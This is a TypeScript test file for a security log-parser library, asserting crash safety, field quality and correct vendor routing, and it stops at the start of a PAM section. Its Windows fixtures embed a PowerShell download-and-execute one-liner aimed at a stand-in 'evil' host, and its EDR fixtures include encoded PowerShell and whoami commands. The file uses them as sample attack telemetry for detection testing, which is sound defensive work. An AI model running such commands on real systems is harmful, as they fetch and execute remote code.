/**
 * The parser universe: every one of the ~3,838 parsers, under test.
 *
 * "3,864 Log Parsers" is a headline claim, and until this file the honest
 * number behind it was: 298 identities (7.8%) ever fired under any test, and
 * nothing anywhere asserted that the OTHER 92% could even be executed without
 * throwing. This harness makes three guarantees across the ENTIRE chain:
 *
 *  1. CRASH SAFETY, UNIVERSALLY EXECUTED. Every unclaimed line runs the whole
 *     dispatch chain — every parser's gate executes against it. The adversarial
 *     battery (malformed JSON, NULs, truncated multibyte, homoglyphs, huge
 *     lines, mutated real vendor lines) therefore executes every gate hundreds
 *     of times and asserts parseLogLine NEVER throws and never stalls
 *     (>250 ms/line = a latent ReDoS on the ingest hot path).
 *
 *  2. SHAPE VALIDITY FOR EVERYTHING CLAIMED. Any parser that fires must emit a
 *     legal event: a known level, a real timestamp (an invalid Date poisons
 *     time-ordered queries downstream), a port in range, string-typed identity
 *     fields. A parser that fires and emits garbage is worse than one that
 *     never fires.
 *
 *  3. A COVERAGE RATCHET. Claim-coverage (identities exercised by the corpus)
 *     is measured and pinned with a floor — it can grow, it cannot silently
 *     shrink. The floor is intentionally the MEASURED value, not a target:
 *     an aspirational floor would fail forever and get deleted; a ratchet
 *     turns every future corpus addition into permanent progress.
 *
 * The uncovered list is written to tests/fixtures/parser-coverage-gaps.txt on
 * every run, so growing the corpus is a visible, trackable backlog rather
 * than an unknown.
 *
 * Run:  npx tsx tests/parser-universe.test.ts
 *
 * #StumpIndustriesLLC;)
 */

if (!process.env.DATABASE_URL) process.env.DATABASE_URL = "postgresql://test:test@localhost:5432/test";
if (!process.env.SESSION_SECRET) process.env.SESSION_SECRET = "x".repeat(32);
if (!process.env.FIELD_ENCRYPTION_KEY) process.env.FIELD_ENCRYPTION_KEY = "x".repeat(64);

import fs from "fs";
import path from "path";
import { fileURLToPath } from "url";
import { parseLogLine } from "../server/logParsers";
import { OUT_OF_BOX_RULES } from "../server/outOfBoxRules";
import { parseClarotyDragosSyslog } from "../server/parsers/pack17-batch-15-json-parsers";
import { parseBarracuda, parseSophos } from "../server/parsers/pack02-sonicwall";
import { parseVPCFlowLog, parseIptables, parseAuditd } from "../server/parsers/pack01-cef";
import { parseMikrotik } from "../server/parsers/pack03-apache-tomcat";
import { parseCiscoAnyConnectB228Syslog } from "../server/parsers/pack20-batch-228-extended-vpn-remote-access-cisco-a";
import { normalizeOutcomeFields, _extractDetectionFields, _kvq, _kvqLoose, decodeXmlEntities, unescapeCefValue, normalizeLevel, _iocUrl, _extractIOCsFromMessage, inferLevelFromText, _restorePrimitiveCoercion, normalizeAction } from "../server/parsers/common";
import { parseMetasploit } from "../server/parsers/pack17-batch-15-json-parsers";
import { parseNikto } from "../server/parsers/pack03-apache-tomcat";
import { parseNmapText } from "../server/parsers/pack13-juniper-fortinac-varonis-proofpoint-tap-mime";
import { parseSymantecEP } from "../server/parsers/pack02-sonicwall";
import { parseProofpointTAPJson } from "../server/parsers/pack16-batch-33-json-parsers-email-security-pam-ide";
import { parseAuthLog } from "../server/parsers/pack01-cef";
import { parseIntSightsJson, parseCorelightB226Json } from "../server/parsers/pack19-batch-211-privileged-access-workstation-paw";
import { parseIriusRiskJson } from "../server/parsers/pack24-batch-296-extended-cloud-compliance";
import { parseSymantecSEP } from "../server/parsers/pack17-batch-15-json-parsers";

const ROOT = path.join(path.dirname(fileURLToPath(import.meta.url)), "..");

let passed = 0, failed = 0;
const fails: string[] = [];
function ok(cond: any, msg: string) {
  if (cond) { passed++; }
  else { failed++; fails.push(msg); console.log(`  ✗ FAIL: ${msg}`); }
}

// ── The universe: every parser identity declared in the source ───────────────
// The parser library is a dispatch barrel (server/logParsers.ts) plus pack
// modules under server/parsers/ — the universe is declared across all of them.
const srcFiles: string[] = ["logParsers.ts", ...fs.readdirSync(path.join(ROOT, "server", "parsers"))
  .filter((f) => f.endsWith(".ts")).sort().map((f) => path.join("parsers", f))]
  .map((f) => fs.readFileSync(path.join(ROOT, "server", f), "utf8"));
const src = srcFiles.join("\n");
// Line index (in src.split("\n") space) at which each source file ends. A
// function-body slice bounded only by "the next function" would otherwise run
// across a file boundary and swallow the next file's header and imports.
const _fileEndLines: number[] = (() => {
  const out: number[] = []; let acc = 0;
  for (const t of srcFiles) { acc += t.split("\n").length; out.push(acc); }
  return out;
})();
const fileEndOfLine = (line: number) => _fileEndLines.find((e) => e > line) ?? _fileEndLines[_fileEndLines.length - 1];
const universe = new Set([...src.matchAll(/parserUsed: "([^"]+)"/g)].map((m) => m[1]));
// Template-literal identities (`zeek-${type}` etc.) are matched by prefix.
const templatePrefixes = [...src.matchAll(/parserUsed: `([^$`]+)\$\{/g)].map((m) => m[1]);
console.log(`parser identities in source: ${universe.size} (+${templatePrefixes.length} templated families)`);

// ── Corpus lines ─────────────────────────────────────────────────────────────
const corpusDir = path.join(ROOT, "tests", "fixtures", "parser-corpus");
const corpus: Array<{ label: string; line: string }> = [];
for (const f of fs.readdirSync(corpusDir)) {
  if (f.endsWith(".json")) corpus.push(...JSON.parse(fs.readFileSync(path.join(corpusDir, f), "utf8")));
}
console.log(`corpus lines: ${corpus.length}`);

// ── 1+2. Every corpus line parses crash-free into a VALID shape ──────────────
const LEVELS = new Set(["error", "warn", "info", "debug"]);
const covered = new Set<string>();
{
  console.log("\n=== every claimed result is a legal event ===");
  let shapeBad = 0;
  for (const e of corpus) {
    let r: any;
    try { r = parseLogLine(e.line); } catch (err: any) {
      ok(false, `parseLogLine THREW on corpus line '${e.label}': ${err?.message}`);
      continue;
    }
    if (!r) continue;
    if (r.parserUsed) covered.add(r.parserUsed);
    const bad: string[] = [];
    if (!LEVELS.has(r.level)) bad.push(`level='${r.level}'`);
    const t = r.timestamp instanceof Date ? r.timestamp.getTime() : NaN;
    if (!Number.isFinite(t)) bad.push(r.timestamp instanceof Date ? "timestamp=InvalidDate" : `timestamp not a Date (${typeof r.timestamp})`);
    if (r.port !== undefined && r.port !== null && !(Number.isInteger(r.port) && r.port >= 0 && r.port <= 65535)) bad.push(`port=${r.port}`);
    for (const f of ["sourceIp", "destinationIp", "user", "message"] as const) {
      if (r[f] !== undefined && r[f] !== null && typeof r[f] !== "string") bad.push(`${f}=${typeof r[f]}`);
    }
    if (bad.length) { shapeBad++; ok(false, `'${e.label}' (${r.parserUsed}): ${bad.join(", ")}`); }
  }
  ok(shapeBad === 0, `all ${corpus.length} corpus results are shape-valid (${shapeBad} bad)`);
  if (shapeBad === 0) console.log(`  ✓ all ${corpus.length} corpus results are shape-valid`);
}

// ── 2b. Field-quality audit on CURATED vendor lines ─────────────────────────
{
  console.log("\n=== field quality: no garbage in IP / user / protocol / message ===");
  // Shape-validity (above) proves a field has the right TYPE. This proves it
  // holds a meaningful VALUE. Restricted to curated vendor lines — the gen-*
  // synthetic lines carry filler values ("v1") that a parser faithfully
  // extracts, so counting those would manufacture defects that do not exist.
  //
  // Found and fixed by this block: CloudTrail writing a service DNS name into
  // sourceIp, Zeek's dhcp.log/files.log/weird.log columns landing a MAC, a UID
  // and a weird-name in destinationIp/protocol, Palo Alto / FortiGate /
  // Hillstone / Keycloak passing "", "N/A", "unknown" and "null" through as
  // usernames, and GCP VPC flow logs rendering an empty message.
  const V4 = /^\d{1,3}(\.\d{1,3}){3}$/;
  const isIp = (v: string) => {
    const bare = v.split("/")[0];
    if (V4.test(bare)) return bare.split(".").every((o) => Number(o) <= 255);
    if (/^([0-9a-fA-F]{1,4}:){7}[0-9a-fA-F]{1,4}$/.test(bare)) return true;
    return bare.includes("::") && /^[0-9a-fA-F:]+$/.test(bare);
  };
  const PLACEHOLDER = /^(?:-+|n\/?a|null|none|unknown|undefined|nil|\?+|\*+|empty|<none>|not_available)$/i;
  const LEVELS = new Set(["debug", "info", "warn", "warning", "error", "critical", "alert", "emergency", "notice", "fatal", "trace"]);
  const NOW = Date.now();
  // The same allowance the year-less inference makes for device clock skew.
  const FUTURE_TOL = 26 * 60 * 60 * 1000;
  const bad: string[] = [];
  let audited = 0;
  for (const e of corpus) {
    if (String((e as any).label ?? "").startsWith("gen-")) continue;
    audited++;
    let r: any; try { r = parseLogLine(e.line); } catch { continue; }
    if (!r) continue;
    for (const f of ["sourceIp", "destinationIp"] as const) {
      const v = r[f];
      if (v == null || v === "") continue;
      if (typeof v !== "string" || !isIp(v)) bad.push(`${r.parserUsed} ${f}=${JSON.stringify(v).slice(0, 40)}`);
    }
    if (typeof r.user === "string" && (r.user.trim() === "" || PLACEHOLDER.test(r.user.trim())))
      bad.push(`${r.parserUsed} user=${JSON.stringify(r.user)}`);
    if (typeof r.protocol === "string" && r.protocol && !/^[a-z0-9_.\/+-]{1,12}$/i.test(r.protocol))
      bad.push(`${r.parserUsed} protocol=${JSON.stringify(r.protocol).slice(0, 36)}`);
    if (r.message == null || String(r.message).trim() === "")
      bad.push(`${r.parserUsed} empty message`);
    // A timestamp AHEAD of now is the worst of these: it sorts to the top of
    // every time-ordered view, falls outside every retention window, and can
    // never be joined by a time-windowed correlation rule. Found 15 of them —
    // year-less formats (RFC-3164, Snort fast-alert, klog) stamped with the
    // CURRENT year even when that month/day has not happened yet this year.
    if (r.timestamp != null) {
      const ms = r.timestamp instanceof Date ? r.timestamp.getTime() : Date.parse(String(r.timestamp));
      if (!Number.isFinite(ms)) bad.push(`${r.parserUsed} invalid timestamp`);
      else if (ms > NOW + FUTURE_TOL) bad.push(`${r.parserUsed} ts in the future: ${new Date(ms).toISOString()}`);
      else if (ms < Date.parse("2000-01-01")) bad.push(`${r.parserUsed} ts before 2000: ${new Date(ms).toISOString()}`);
    }
    if (typeof r.level === "string" && r.level && !LEVELS.has(r.level.toLowerCase()))
      bad.push(`${r.parserUsed} level=${JSON.stringify(r.level).slice(0, 30)}`);
    // `source` is a low-cardinality origin label and a groupBy dimension on the
    // analytics endpoints — the Azure parser was putting the full ~120-char ARM
    // resource path there, so every VM/vault/tenant became its own group.
    if (typeof r.source === "string" && (r.source.length > 48 || /\s{2,}/.test(r.source)))
      bad.push(`${r.parserUsed} source=${JSON.stringify(r.source).slice(0, 44)}`);
    for (const f of ["hostname", "action"] as const) {
      const v = r[f];
      if (typeof v === "string" && v && PLACEHOLDER.test(v.trim()))
        bad.push(`${r.parserUsed} ${f}=${JSON.stringify(v)}`);
    }
    // An IP in the user field is the mirror of a hostname in an IP field: it
    // makes identity correlation join on something that is not an identity.
    if (typeof r.user === "string" && r.user && isIp(r.user))
      bad.push(`${r.parserUsed} user is an IP: ${r.user}`);
  }
  const uniq = [...new Set(bad)];
  ok(uniq.length === 0,
    `${audited} curated vendor lines: no non-IP in an IP field, no placeholder user/host/action, no malformed protocol, no empty message, no future timestamp, no off-enum level, no high-cardinality source${uniq.length ? " — " + uniq.slice(0, 8).join("; ") : ""}`);
  if (uniq.length === 0) console.log(`  ✓ ${audited} curated vendor lines carry meaningful values in every populated field`);
}

// ── 2c. Year-less timestamp inference never lands in the future ──────────────
{
  console.log("\n=== year-less formats: the inferred year is the most recent, not the current ===");
  // RFC-3164 (and Snort fast-alert, and klog) carry no year. Stamping the
  // CURRENT year is wrong whenever the month/day is later in the year than
  // today — an "Oct 15" line read on Aug 1 is from LAST October. The old rule
  // special-cased only December-in-January, so every other backdated month was
  // stamped months into the FUTURE: sorted to the top of every time-ordered
  // view, outside every retention window, unjoinable by any time-windowed
  // correlation rule. This walks all twelve months, so the assertion holds
  // whatever today's date happens to be when CI runs.
  const TOL = 26 * 60 * 60 * 1000;            // the device-clock-skew allowance
  const YEAR_PLUS = 366 * 24 * 3600_000 + TOL;
  const MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"];
  const now = Date.now();
  const offenders: string[] = [];
  for (const mon of MONTHS) {
    for (const line of [
      `<34>${mon} 15 14:22:31 host01 sshd[1]: Failed password for root from 198.51.100.9 port 22 ssh2`,
      `<13>${mon} 15 14:22:31 host01 someprog: routine status line`,
    ]) {
      // parseLogLine must never THROW. When it did — a parser handing a
      // non-string to `action`, which normalizeAction then lowercased — this
      // unguarded call killed the whole suite with a stack trace instead of
      // reporting a named failure, which is the least useful way for a gate to
      // fail. Catch it here so the offender is named.
      let r: any = null;
      try { r = parseLogLine(line); }
      catch (e: any) { offenders.push(`${mon}: parseLogLine THREW: ${String(e?.message ?? e).slice(0, 80)}`); continue; }
      if (!r?.timestamp) { offenders.push(`${mon}: no timestamp`); continue; }
      const ms = r.timestamp instanceof Date ? r.timestamp.getTime() : Date.parse(String(r.timestamp));
      if (ms - now > TOL) offenders.push(`${mon} → ${new Date(ms).toISOString()} (future)`);
      // It must be the MOST RECENT occurrence of that month/day, not an older
      // one — a rule that just subtracts a year unconditionally would pass the
      // future check while dating everything a year stale.
      else if (now - ms > YEAR_PLUS) offenders.push(`${mon} → ${new Date(ms).toISOString()} (stale)`);
      // And the month/day the line actually named must survive the inference.
      else if (new Date(ms).getUTCMonth() !== MONTHS.indexOf(mon)) {
        offenders.push(`${mon} → month became ${new Date(ms).getUTCMonth()}`);
      }
    }
  }
  ok(offenders.length === 0,
    `all 12 RFC-3164 months infer the most recent occurrence, never a future or stale one${offenders.length ? " — " + offenders.slice(0, 6).join("; ") : ""}`);
  if (offenders.length === 0) console.log("  ✓ 24 year-less lines across all 12 months land in the past, within one year");
}

// ── 2d. JSON \u-escaped keys must not defeat the dispatch prefilter ─────────
{
  console.log("\n=== \\u-escaped JSON keys still reach their parser ===");
  // The JSON lane is the one place where the prefilter and the real gate read
  // DIFFERENT text: the gates inspect the PARSED object, the 3-gram index is
  // built from the RAW line. JSON lets any key character be written as a \u
  // escape, which JSON.parse resolves — so the gate sees the key and the index
  // does not, and the prefilter skips a parser that would have claimed the line.
  // Escaping one character of one key across the corpus reproduced this 225
  // times, including lines routed to the WRONG parser rather than merely
  // falling through to the generic JSON handler.
  const escOf = (c: string) => "\\u" + c.charCodeAt(0).toString(16).padStart(4, "0");
  let tested = 0; const changed: string[] = [];
  for (const e of corpus) {
    const line = e.line;
    if (!line || !line.trimStart().startsWith("{")) continue;
    const base = (parseLogLine(line) as any)?.parserUsed;
    if (!base) continue;
    for (const m of [...line.matchAll(/"([A-Za-z_][A-Za-z0-9_.]{2,})"\s*:/g)].slice(0, 8)) {
      const key = m[1];
      for (let i = 0; i < key.length; i++) {
        const mutated = line.slice(0, m.index! + 1) + key.slice(0, i) + escOf(key[i])
                      + key.slice(i + 1) + line.slice(m.index! + 1 + key.length);
        try { JSON.parse(mutated); } catch { continue; }
        tested++;
        let got: string | undefined;
        try { got = (parseLogLine(mutated) as any)?.parserUsed; } catch { got = "THROW"; }
        if (got !== base) changed.push(`${base} → ${got} (key ${key})`);
      }
    }
  }
  const uniq = [...new Set(changed)];
  ok(uniq.length === 0,
    `${tested} \\u-escaped-key mutations route exactly as the unescaped line does${uniq.length ? " — " + uniq.slice(0, 6).join("; ") : ""}`);
  if (uniq.length === 0) console.log(`  ✓ ${tested} escaped-key mutations: routing identical to the plain line`);
}

// ── 2e. Windows: a specialist parser must not be shadowed by the generic one ──
{
  console.log("\n=== windows: specialist parsers are reachable; payload fields survive ===");
  // Dispatch is source-ordered and parseWindowsEventLog sits near the TOP of the
  // chain, claiming ANY line with a recognizable EventID. Every richer Windows
  // parser is defined THOUSANDS of lines later, so for text/XML input they were
  // structurally unreachable: a 4104 arrived as a flat info-level
  // "Windows Event 4104" with the deobfuscated script body discarded, and a 4662
  // carrying the DS-Replication-Get-Changes GUID — DCSync, the highest-fidelity
  // AD credential-theft signal there is — arrived indistinguishable from routine
  // directory access. These assert the payload field, not the wording.
  const T = "2026-07-30T11:22:33Z";
  const cases: Array<{ name: string; line: string; want: RegExp; parser?: RegExp; level?: string }> = [
    { name: "4104 script block (XML/WEF)",
      line: `<Event><System><Provider Name="Microsoft-Windows-PowerShell"/><EventID>4104</EventID><TimeCreated SystemTime="${T}"/><Computer>WS01</Computer></System><EventData><Data Name="ScriptBlockText">IEX (New-Object Net.WebClient).DownloadString('http://evil/x.ps1')</Data></EventData></Event>`,
      want: /DownloadString/, parser: /PowerShell/i, level: "error" },
    { name: "4104 script block (key=value)",
      line: `EventID=4104 Computer=WS01 TimeCreated=${T} PowerShell Path=C:\\x.ps1 ScriptBlockText=IEX (New-Object Net.WebClient).DownloadString('http://evil/x.ps1') UserName=CORP\\jdoe`,
      want: /DownloadString/, parser: /PowerShell/i, level: "error" },
    { name: "4662 DCSync replication GUID",
      line: `EventID=4662 Computer=DC01 TimeCreated=${T} SubjectUserName=svc_bkp ObjectType=domainDNS Properties={1131f6aa-9c07-11d1-f79f-00c04fc2dcd2} AccessMask=0x100`,
      want: /DCSYNC/i, level: "error" },
    { name: "4624 LogonType",
      line: `EventID=4624 Computer=WS01 TimeCreated=${T} TargetUserName=svc_sql LogonType=3 IpAddress=10.0.0.9 IpPort=49871`,
      want: /logonType=3/ },
    { name: "4625 SubStatus (real failure reason)",
      line: `EventID=4625 Computer=WS01 TimeCreated=${T} TargetUserName=admin LogonType=3 Status=0xC000006D SubStatus=0xC000006A IpAddress=10.0.0.5`,
      want: /subStatus=0xC000006A/ },
    { name: "4769 Kerberoasting RC4 ticket",
      line: `EventID=4769 Computer=DC01 TimeCreated=${T} TargetUserName=svc_sql ServiceName=MSSQLSvc/db01 TicketEncryptionType=0x17 IpAddress=10.0.0.9`,
      want: /ticketEncryption=0x17/ },
    { name: "7045 service image path",
      line: `EventID=7045 Computer=WS01 TimeCreated=${T} ServiceName=EvilSvc ImagePath=C:\\Windows\\Temp\\payload.exe ServiceStartType=auto`,
      want: /payload\.exe/ },
    { name: "5145 SMB relative target",
      line: `EventID=5145 Computer=FS01 TimeCreated=${T} SubjectUserName=jdoe ShareName=\\\\*\\ADMIN$ RelativeTargetName=PSEXESVC.exe AccessMask=0x100180`,
      want: /PSEXESVC\.exe/ },
  ];
  const bad: string[] = [];
  for (const c of cases) {
    let r: any; try { r = parseLogLine(c.line); } catch (e: any) { bad.push(`${c.name}: THROW ${e?.message}`); continue; }
    if (!r) { bad.push(`${c.name}: not claimed`); continue; }
    if (!c.want.test(String(r.message))) bad.push(`${c.name}: payload missing from message — ${String(r.message).slice(0, 90)}`);
    if (c.parser && !c.parser.test(String(r.parserUsed))) bad.push(`${c.name}: claimed by ${r.parserUsed}, specialist shadowed`);
    if (c.level && r.level !== c.level) bad.push(`${c.name}: level=${r.level}, want ${c.level}`);
    // The event's own time must survive — a specialist that stamps new Date()
    // makes a replayed backlog look like it all happened at ingest.
    const ms = r.timestamp instanceof Date ? r.timestamp.getTime() : NaN;
    if (!Number.isFinite(ms) || Math.abs(ms - Date.parse(T)) > 1000) bad.push(`${c.name}: event time lost (${r.timestamp})`);
  }
  ok(bad.length === 0,
    `${cases.length} Windows events: specialist reachable, payload field and event time survive${bad.length ? " — " + bad.slice(0, 5).join("; ") : ""}`);
  if (bad.length === 0) console.log(`  ✓ ${cases.length} Windows events keep the field their detection keys on`);
}

// ── 2f. Protocol is ONE canonical spelling across every vendor ───────────────
{
  console.log("\n=== protocol: one canonical spelling, never a raw IANA number ===");
  // Each vendor writes the protocol its own way and every parser passed the raw
  // token through, so the SAME protocol was stored three ways — "tcp" (72 corpus
  // lines), "TCP" (28) and "Tcp" (1). Suricata, AWS Network Firewall, Azure
  // Firewall, Zscaler, Sophos XG, Snort3, Defender, CEF and LEEF all emit
  // uppercase, so a rule written `protocol=tcp` silently missed every one of them.
  // FortiGate/CEF/LEEF/OPNsense had the same effect with raw IANA numbers
  // (proto=6). safeProto folds case and resolves the numbers.
  const offenders: string[] = [];
  let checked = 0;
  for (const e of corpus) {
    if (String((e as any).label ?? "").startsWith("gen-")) continue;
    let r: any; try { r = parseLogLine(e.line); } catch { continue; }
    const v = r?.protocol;
    if (v == null) continue;
    checked++;
    const sv = String(v);
    if (sv !== sv.toLowerCase()) offenders.push(`${r.parserUsed}: ${JSON.stringify(sv)} not lowercase`);
    else if (/^\d+$/.test(sv)) offenders.push(`${r.parserUsed}: ${JSON.stringify(sv)} is a raw IANA number`);
    else if (sv.trim() === "") offenders.push(`${r.parserUsed}: empty protocol should be undefined`);
  }
  const uniq = [...new Set(offenders)];
  ok(uniq.length === 0,
    `${checked} curated lines with a protocol: all lowercase, none a raw IANA number${uniq.length ? " — " + uniq.slice(0, 6).join("; ") : ""}`);
  if (uniq.length === 0) console.log(`  ✓ ${checked} protocol values in one canonical spelling`);

  // And the mapping itself must be right, not merely consistent.
  const cases: [string, string][] = [
    ['date=2026-07-30 time=10:00:00 devname="FG01" type="traffic" srcip=203.0.113.9 srcport=51515 dstip=10.1.1.50 dstport=445 action="deny" proto=6', "tcp"],
    ['date=2026-07-30 time=10:00:00 devname="FG01" type="traffic" srcip=203.0.113.9 srcport=51515 dstip=10.1.1.50 dstport=53 action="accept" proto=17', "udp"],
    ['CEF:0|Forcepoint|NGFW|1.0|1|Conn|5|src=203.0.113.9 dst=10.1.1.50 dpt=445 proto=6', "tcp"],
  ];
  const wrong: string[] = [];
  for (const [line, want] of cases) {
    let r: any; try { r = parseLogLine(line); } catch { wrong.push("throw"); continue; }
    if (r?.protocol !== want) wrong.push(`${r?.parserUsed}: got ${JSON.stringify(r?.protocol)}, want ${want}`);
  }
  ok(wrong.length === 0,
    `numeric IANA protocols resolve to their name${wrong.length ? " — " + wrong.join("; ") : ""}`);
}

// ── 2g. Identity providers: a FAILED auth must not look like a success ───────
{
  console.log("\n=== identity: failures are distinguishable; the other party survives ===");
  // Azure AD writes resultType as a NUMERIC error-code string ("0" success,
  // "50126" bad password) and the failure detail under properties.status. The
  // parser compared resultType against the literal "Failure", so it never matched
  // and EVERY sign-in — success and failure alike — came out info/SignInLogs with
  // action "Sign-in activity". Password-spray and brute-force content had nothing
  // to key on. Okta's target[] was read only for an AppInstance displayName, so
  // the target USER was discarded — which is the whole signal for
  // user.mfa.factor.deactivate naming a victim (MFA removal).
  const fails: string[] = [];
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };

  const aadFail = P({ time: "2026-07-30T10:02:00Z", category: "SignInLogs", operationName: "Sign-in activity",
    resultType: "50126", properties: { userPrincipalName: "jdoe@corp.com", ipAddress: "203.0.113.9",
      status: { errorCode: 50126, failureReason: "Invalid username or password" } } });
  const aadOk = P({ time: "2026-07-30T10:00:00Z", category: "SignInLogs", operationName: "Sign-in activity",
    resultType: "0", properties: { userPrincipalName: "jdoe@corp.com", ipAddress: "203.0.113.9",
      status: { errorCode: 0 }, appDisplayName: "Office365" } });
  if (!aadFail || !aadOk) fails.push("azure sign-in not claimed");
  else {
    // The whole point: the two must not be indistinguishable.
    if (aadFail.level === aadOk.level && aadFail.action === aadOk.action) {
      fails.push(`azure: failure and success identical (level=${aadFail.level} action=${aadFail.action})`);
    }
    if (!/fail/i.test(String(aadFail.message))) fails.push(`azure: failure not evident in message — ${String(aadFail.message).slice(0, 70)}`);
    if (aadFail.level === "info") fails.push("azure: a failed sign-in is still info");
    if (aadFail.category !== "authentication") fails.push(`azure: category=${aadFail.category}, want authentication`);
  }

  const okta = P({ eventType: "user.mfa.factor.deactivate", outcome: { result: "SUCCESS" },
    actor: { alternateId: "admin@corp.com" }, target: [{ alternateId: "victim@corp.com", type: "User" }],
    client: { ipAddress: "203.0.113.9" }, published: "2026-07-30T10:01:00.000Z" });
  if (!okta) fails.push("okta not claimed");
  else if (!String(okta.message).includes("victim@corp.com")) {
    fails.push(`okta: target user dropped — ${String(okta.message).slice(0, 70)}`);
  }
  // A self-service action names the same principal twice; that is not a target.
  const oktaSelf = P({ eventType: "user.account.update_password", outcome: { result: "SUCCESS" },
    actor: { alternateId: "jdoe@corp.com" }, target: [{ alternateId: "jdoe@corp.com", type: "User" }],
    client: { ipAddress: "10.0.0.5" }, published: "2026-07-30T10:01:00.000Z" });
  if (oktaSelf && /target=/.test(String(oktaSelf.message))) {
    fails.push("okta: self-service action reported a target");
  }

  const ol = P({ event_type_id: 6, actor_user_name: "jdoe@corp.com", ipaddr: "203.0.113.9",
    notes: "Failed authentication", created_at: "2026-07-30T10:00:00Z" });
  if (!ol) fails.push("onelogin not claimed");
  else {
    if (!String(ol.message).includes("Failed authentication")) fails.push(`onelogin: notes dropped — ${JSON.stringify(String(ol.message))}`);
    if (ol.level !== "warn") fails.push(`onelogin: failed auth level=${ol.level}, want warn`);
  }

  ok(fails.length === 0,
    `identity providers distinguish failure from success and keep the other party${fails.length ? " — " + fails.join("; ") : ""}`);
  if (fails.length === 0) console.log("  ✓ azure-ad / okta / onelogin: failures evident, target identity preserved");
}

// ── 2h. A parser must not claim another vendor's records ────────────────────
{
  console.log("\n=== vendor attribution: over-broad gates do not steal other products ===");
  // A gate keyed on universal field names claims other vendors' logs, and the
  // result is worse than an unparsed line: it looks like real, trustworthy
  // telemetry filed under the wrong product, with that product's own fields
  // dropped. parseOneIdentityJson accepted a bare `Type` + `User`, so a real
  // CyberArk PAS record — a privileged password retrieval for root — was labelled
  // One Identity Safeguard with its Safe / TargetUser / ActionType discarded.
  const cases: Array<{ name: string; line: any; mustNotBe: RegExp; wantLike?: RegExp }> = [
    { name: "CyberArk PAS retrieve-password",
      line: { Type: "CyberArk", PAMActionID: 295, Username: "jdoe", User: "jdoe",
              ActionType: "Retrieve password", Safe: "UnixRoot", TargetUser: "root",
              SourceHost: "203.0.113.9", Timestamp: "2026-07-30T10:00:00Z" },
      mustNotBe: /one-?identity/i, wantLike: /cyberark/i },
    // …and the tightening must not cost One Identity its own records.
    { name: "One Identity Safeguard checkout",
      line: { EventType: "PasswordCheckout", Asset: "unix-prod-01", User: "jdoe",
              Account: "root", TicketNumber: "INC123", Timestamp: "2026-07-30T10:00:00Z" },
      mustNotBe: /cyberark/i, wantLike: /one-?identity/i },
  ];
  const bad: string[] = [];
  for (const c of cases) {
    let r: any; try { r = parseLogLine(JSON.stringify(c.line)); } catch (e: any) { bad.push(`${c.name}: THROW`); continue; }
    const p = String(r?.parserUsed ?? "") + " " + String(r?.source ?? "");
    if (c.mustNotBe.test(p)) bad.push(`${c.name}: claimed by the wrong vendor (${r?.parserUsed})`);
    if (c.wantLike && !c.wantLike.test(p)) bad.push(`${c.name}: not attributed to its own vendor (${r?.parserUsed})`);
  }
  ok(bad.length === 0,
    `vendor records are attributed to their own product${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ cyberark and one-identity each claim their own records, not each other's");
}

// ── 2i. EDR: the process command line must reach the event ──────────────────
{
  console.log("\n=== EDR: command line, hostname and vendor attribution ===");
  // The command line is the single field almost every process-execution rule
  // matches on. Four vendors lost it or lost the host it ran on:
  //   - Cortex XDR was claimed by parseSophosCentral, which listed `endpoint_id`
  //     as a "Sophos-distinctive" marker. It is Cortex's PRIMARY field, and Sophos
  //     sits ~47,000 lines earlier in source order, so every Cortex telemetry
  //     record came out as Sophos with a near-empty message.
  //   - Defender's message named the INITIATING (parent) process and never
  //     mentioned ProcessCommandLine at all.
  //   - Carbon Black endpoint events carry no `reason`/`alert_type`, so the message
  //     was a raw JSON dump and process_username never reached `user`.
  //   - SentinelOne v2.1 nests the endpoint under agentRealtimeInfo, so threat
  //     records had NO hostname.
  const P = (o: any) => { try { return parseLogLine(JSON.stringify(o)) as any; } catch { return null; } };
  const bad: string[] = [];
  const check = (name: string, r: any, want: { parser?: RegExp; msg?: RegExp; host?: string; user?: string }) => {
    if (!r) { bad.push(`${name}: not claimed`); return; }
    if (want.parser && !want.parser.test(String(r.parserUsed))) bad.push(`${name}: parser=${r.parserUsed}`);
    if (want.msg && !want.msg.test(String(r.message))) bad.push(`${name}: message missing payload — ${String(r.message).slice(0, 80)}`);
    if (want.host && r.hostname !== want.host) bad.push(`${name}: hostname=${r.hostname}, want ${want.host}`);
    if (want.user && r.user !== want.user) bad.push(`${name}: user=${r.user}, want ${want.user}`);
  };

  check("defender advanced-hunting", P({ Timestamp: "2026-07-30T10:00:00Z", DeviceName: "fin-ws-014",
    AccountName: "jsmith", FileName: "WINWORD.EXE", ActionType: "ProcessCreated",
    ProcessCommandLine: "\"WINWORD.EXE\" /q C:\\Temp\\invoice.docm", InitiatingProcessFileName: "explorer.exe" }),
    { parser: /defender/, msg: /invoice\.docm/, host: "fin-ws-014", user: "jsmith" });

  check("cortex xdr telemetry", P({ endpoint_id: "ep-1", event_type: "PROCESS",
    actor_process_image_name: "powershell.exe", actor_process_command_line: "powershell -enc SQBFAFgA",
    host_name: "WS01", event_timestamp: 1753869600000 }),
    { parser: /cortex/i, msg: /SQBFAFgA/, host: "WS01" });

  check("carbon black procstart", P({ type: "endpoint.event.procstart",
    process_cmdline: "cmd.exe /c whoami", device_name: "WS01", process_username: "jdoe",
    device_external_ip: "203.0.113.9" }),
    { parser: /carbonblack/, msg: /whoami/, host: "WS01", user: "jdoe" });

  check("sentinelone v2.1 threat", P({ threatInfo: { threatName: "invoice.exe", classification: "Malware",
    mitigationStatus: "not_mitigated" }, agentRealtimeInfo: { agentComputerName: "FIN-WS-22", agentIp: "10.20.30.41" } }),
    { parser: /sentinelone/, host: "FIN-WS-22" });

  // …and Sophos must still claim its own records after the gate tightening.
  check("sophos central (own record)", P({ endpoint_id: "e-1", endpoint_type: "computer",
    customer_id: "c-1", severity: "high", type: "Event::Endpoint::Threat::Detected",
    name: "Mal/Generic-S", threat: "Mal/Generic-S", location: "WS01" }),
    { parser: /sophos/, host: "WS01" });

  ok(bad.length === 0,
    `EDR events keep their command line, host and vendor${bad.length ? " — " + bad.join("; ") : ""}`);
  if (bad.length === 0) console.log("  ✓ defender / cortex / carbonblack / sentinelone / sophos each keep their payload");
}

// ── 2j. Privileged access: no vendor swallows another's audit records ───────
{
  console.log("\n=== PAM/vault: correct vendor, failure distinguishable ===");
